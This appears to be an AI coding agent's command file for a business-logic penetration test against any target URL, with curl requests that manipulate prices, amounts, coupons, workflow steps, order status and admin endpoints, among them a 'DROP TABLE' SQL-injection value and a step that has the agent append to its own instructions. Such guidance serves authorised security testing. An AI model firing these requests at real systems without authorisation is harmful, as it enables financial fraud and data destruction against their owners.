# Business Logic Testing

Target: $ARGUMENTS

Execute a full business logic security assessment (OWASP WSTG-BUSL). Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "business-logic"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

Recon first — identify:
- Pricing / payment flows
- Quantity / amount fields
- Multi-step workflows (checkout, approval, onboarding)
- Coupons / discount codes
- Transfer / payout endpoints
- Role-gated approval processes
- Status fields (pending → approved → paid)

---

## Phase 2 & 3 — Discovery and Attack

### Test 1 — Negative Values / Integer Overflow (WSTG-BUSL-05)
Send negative amounts in price, quantity, or transfer fields:
```bash
# Negative quantity — may result in credit
curl -s -X POST {TARGET_URL}/api/cart/add \
  -H "Content-Type: application/json" \
  -d '{"product_id":1,"quantity":-1,"price":100}'

# Negative payout amount
curl -s -X POST {TARGET_URL}/api/payout/create \
  -H "Content-Type: application/json" \
  -d '{"amount":-500,"account_id":123}'

# Integer overflow: MAX_INT + 1
curl -s -X POST {TARGET_URL}/api/transfer \
  -H "Content-Type: application/json" \
  -d '{"amount":2147483648}'

# Zero amount
curl -s -X POST {TARGET_URL}/api/order/place \
  -H "Content-Type: application/json" \
  -d '{"amount":0,"items":[{"id":1,"qty":1}]}'
```

### Test 2 — Price Manipulation (WSTG-BUSL-01)
If price is sent client-side, modify it:
```bash
# Capture normal add-to-cart and replay with lower price
curl -s -X POST {TARGET_URL}/api/cart/add \
  -H "Content-Type: application/json" \
  -d '{"product_id":1,"quantity":1,"price":0.01}'

# Place order referencing the modified cart item price
curl -s -X POST {TARGET_URL}/api/order/place \
  -H "Content-Type: application/json" \
  -d '{"cart_id":123,"total":0.01}'
```

### Test 3 — Workflow Step Bypass (WSTG-BUSL-06)
Skip required steps in multi-step flows (e.g., skip payment, skip verification):
```bash
# Try to reach final step URL directly without completing intermediate steps
# Step 1 is usually: /checkout/cart
# Step 2: /checkout/address
# Step 3: /checkout/payment
# Step 4: /checkout/confirm  ← try to reach without steps 1-3
curl -s -X POST {TARGET_URL}/api/checkout/confirm \
  -H "Content-Type: application/json" \
  -d '{"order_id":12345}'

# Try to approve a payout without going through review step
curl -s -X POST {TARGET_URL}/api/payout/approve \
  -H "Content-Type: application/json" \
  -d '{"payout_id":1}'

# Try to trigger "paid" status directly
curl -s -X POST {TARGET_URL}/api/order/status/update \
  -H "Content-Type: application/json" \
  -d '{"order_id":1,"status":"paid"}'
```

### Test 4 — Coupon / Discount Abuse (WSTG-BUSL-04)
```bash
# Apply same coupon multiple times in one request
curl -s -X POST {TARGET_URL}/api/coupon/apply \
  -H "Content-Type: application/json" \
  -d '{"coupon_codes":["SAVE10","SAVE10","SAVE10"]}'

# Apply coupon after order is placed
curl -s -X POST {TARGET_URL}/api/order/123/coupon \
  -H "Content-Type: application/json" \
  -d '{"code":"SAVE10"}'

# Stack incompatible coupons
curl -s -X POST {TARGET_URL}/api/cart/apply-coupons \
  -H "Content-Type: application/json" \
  -d '{"codes":["VIP50","NEWUSER30","SALE20"]}'
```

### Test 5 — Race Condition on Single-Use Resources (WSTG-BUSL-09)
Send simultaneous requests to use a resource (coupon, balance, token) that should only be consumed once:
```bash
# Fire 10 concurrent requests to redeem the same coupon
seq 10 | xargs -P 10 -I {} curl -s -X POST {TARGET_URL}/api/coupon/redeem \
  -H "Content-Type: application/json" \
  -d '{"coupon":"SINGLE_USE_CODE","user_id":123}' \
  -o /tmp/race_{}.json

# Check results
grep -l '"success":true' /tmp/race_*.json | wc -l
# More than 1 = race condition confirmed
```

### Test 6 — Tamper Status / State Fields (WSTG-BUSL-03)
Modify order/payment status fields directly:
```bash
# Try to set status to "completed" or "approved" directly
curl -s -X PUT {TARGET_URL}/api/order/123 \
  -H "Content-Type: application/json" \
  -d '{"status":"approved","payment_status":"paid"}'

curl -s -X PATCH {TARGET_URL}/api/transaction/456 \
  -H "Content-Type: application/json" \
  -d '{"status":"completed"}'

# Try transitions that should be blocked (rejected → approved)
curl -s -X POST {TARGET_URL}/api/loan/status \
  -H "Content-Type: application/json" \
  -d '{"loan_id":1,"status":"approved","previous_status":"rejected"}'
```

### Test 7 — Limit / Threshold Abuse (WSTG-BUSL-05)
Test if server enforces business limits:
```bash
# Exceed daily transfer limit
curl -s -X POST {TARGET_URL}/api/transfer \
  -H "Content-Type: application/json" \
  -d '{"amount":99999999,"to_account":"attacker"}'

# Order quantity beyond allowed maximum
curl -s -X POST {TARGET_URL}/api/order/place \
  -H "Content-Type: application/json" \
  -d '{"items":[{"id":1,"qty":100000}]}'

# Withdraw more than account balance
curl -s -X POST {TARGET_URL}/api/wallet/withdraw \
  -H "Content-Type: application/json" \
  -d '{"amount":999999}'
```

### Test 8 — Forced Browsing to Privileged Functions (WSTG-BUSL-02)
Access admin or high-privilege functions as a low-privilege user:
```bash
# Attempt admin functions as regular user
for endpoint in /api/admin/approve /api/admin/delete /api/admin/refund /api/admin/export; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST {TARGET_URL}$endpoint \
    -H "Content-Type: application/json" \
    -d '{"id":1}')
  echo "$code $endpoint"
done
```

### Test 9 — Data Validation Bypass (WSTG-BUSL-01)
Send unexpected data types to fields expecting specific values:
```bash
# String in numeric field
curl -s -X POST {TARGET_URL}/api/transfer \
  -H "Content-Type: application/json" \
  -d '{"amount":"100; DROP TABLE transactions--"}'

# Boolean instead of string
curl -s -X POST {TARGET_URL}/api/kyc/submit \
  -H "Content-Type: application/json" \
  -d '{"verified":true,"documents":[]}'

# Array where scalar expected
curl -s -X POST {TARGET_URL}/api/payment \
  -H "Content-Type: application/json" \
  -d '{"amount":[100,200,300],"currency":["USD","GBP"]}'

# Null/undefined
curl -s -X POST {TARGET_URL}/api/payment \
  -H "Content-Type: application/json" \
  -d '{"amount":null,"currency":null}'
```

### Test 10 — Timing-Based Business Logic (WSTG-BUSL-08)
Test for time-based exploits:
```bash
# Can you act on an expired offer/session?
curl -s -X POST {TARGET_URL}/api/offer/claim \
  -H "Content-Type: application/json" \
  -d '{"offer_id":1,"timestamp":"2020-01-01T00:00:00Z"}'

# Backdate a transaction
curl -s -X POST {TARGET_URL}/api/transaction/create \
  -H "Content-Type: application/json" \
  -d '{"amount":100,"date":"2000-01-01","type":"credit"}'
```

---

## Phase 4 — Confirm

Confirmed if:
- Negative amount causes credit to attacker's account
- Step bypass completes a multi-step workflow without required steps
- Status field manipulation succeeds (response 200 and status changed in subsequent GET)
- Duplicate coupon applied more than once
- Race condition succeeds more than once for a single-use resource
- Balance/limit exceeded without rejection

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Business Logic vulnerabilities on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Business Logic Vulnerability — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which test succeeded, what flow is affected, business impact}

## Vulnerable Endpoint
{URL + method}

## Attack Description
{Which WSTG test, what manipulation was made}

## Proof of Concept

### Steps to Reproduce
1. {Step 1}
2. {Step 2}
3. {Outcome — e.g., "Account balance increased by $500"}

### Curl Commands
```bash
{all relevant curl commands in sequence}
```

### Raw HTTP Requests
```
{full requests with headers and body}
```

### Response Evidence
```
{response confirming the business logic flaw — e.g., updated balance, order confirmation}
```

## Impact
{Concrete financial or data impact — "Attacker can withdraw funds without sufficient balance", "Attacker can skip payment step and receive goods/services for free"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
{Server-side validation of all business rules — amount > 0, balance check, step sequence enforcement, idempotency tokens for single-use operations}
```

---

## Phase 6 — Self-Update

Append new confirmed business logic test vectors to C:\Users\Harikrishna_Valugond\.claude\commands\business-logic.md.
